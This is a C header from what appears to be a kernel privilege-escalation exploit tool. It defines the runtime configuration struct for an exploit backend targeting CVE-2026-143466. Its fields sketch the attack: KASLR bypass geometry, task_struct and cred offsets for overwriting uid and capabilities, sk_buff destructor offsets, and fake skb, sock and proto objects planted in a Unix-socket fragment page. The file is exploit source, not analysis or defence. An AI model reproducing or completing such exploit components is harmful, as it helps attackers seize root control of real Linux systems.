#ifndef LSPRIVILEGE_UAR143466_CONFIG_H
#define LSPRIVILEGE_UAR143466_CONFIG_H

#include <stdint.h>

/* Kernel-dependent configuration for the CVE-2026-143466 backend. All values
 * are loaded at runtime from the LSPrivilege PRIV1 profile
 * (route.cve_2026_143466) so the compiled exploit contains no target
 * addresses, offsets or trace-event IDs. */
typedef struct lspriv_uar143466_config {
    /* Link-time kernel symbol addresses. */
    uint64_t sock_rfree_jt;
    uint64_t sock_wfree_jt;
    uint64_t selinux_state;
    uint64_t init_task;
    uint64_t prepare_creds;
    uint64_t prepare_creds_callsite_off;

    /* KASLR / address-space geometry. */
    uint64_t kaslr_align;
    uint64_t kaslr_max_slide;
    uint64_t direct_map_base;
    uint64_t page_offset;
    uint64_t base_mask;
    uint64_t memstart_align;

    /* Trace event IDs. */
    uint64_t event_inet_sock_set_state;
    uint64_t event_kmem_cache_alloc;
    uint64_t event_mm_page_alloc;

    /* task_struct offsets. */
    uint64_t task_tasks;
    uint64_t task_tasks_prev;
    uint64_t task_cred;

    /* cred offsets. */
    uint64_t cred_uid;
    uint64_t cred_gid;
    uint64_t cred_euid;
    uint64_t cred_egid;
    uint64_t cred_fsuid;
    uint64_t cred_fsgid;
    uint64_t cred_cap_prm;
    uint64_t cred_cap_eff;

    /* sock / proto / sk_buff offsets. */
    uint64_t sock_rmem_alloc;
    uint64_t sock_sk_prot;
    uint64_t sock_sk_forward_alloc;
    uint64_t sock_sk_wmem_alloc;
    uint64_t proto_memory_allocated;
    uint64_t skb_sk;
    uint64_t skb_destructor;
    uint64_t skb_truesize;
    uint64_t skb_users;
    uint64_t skb_head;
    uint64_t skb_end;
    uint64_t skb_cloned;
    uint64_t skb_active_extensions;
    uint64_t skb_fclone_ref;
    uint64_t skb_shinfo_dataref;

    /* ipv6_pinfo offsets. */
    uint64_t ipv6_pinfo_acl;
    uint64_t ipv6_pinfo_opt;
    uint64_t ipv6_pinfo_pktoptions;
    uint64_t ipv6_pinfo_rxpmtu;

    /* TCPv6 slab geometry. */
    uint64_t tcpv6_object_bytes;
    uint64_t tcpv6_objects_per_slab;
    uint64_t off_tcp6_pinfo;
    uint64_t tcpv6_req_bytes;

    /* UDS datagram reclaim geometry. */
    uint64_t uds_order;
    uint64_t uds_gfp;
    uint64_t uds_header_len;

    /* Fake object layout inside the UDS fragment page. */
    uint64_t fake_skb;
    uint64_t fake_shinfo;
    uint64_t fake_sock;
    uint64_t fake_proto;
    uint64_t fake_dummy;
} lspriv_uar143466_config;

#endif /* LSPRIVILEGE_UAR143466_CONFIG_H */
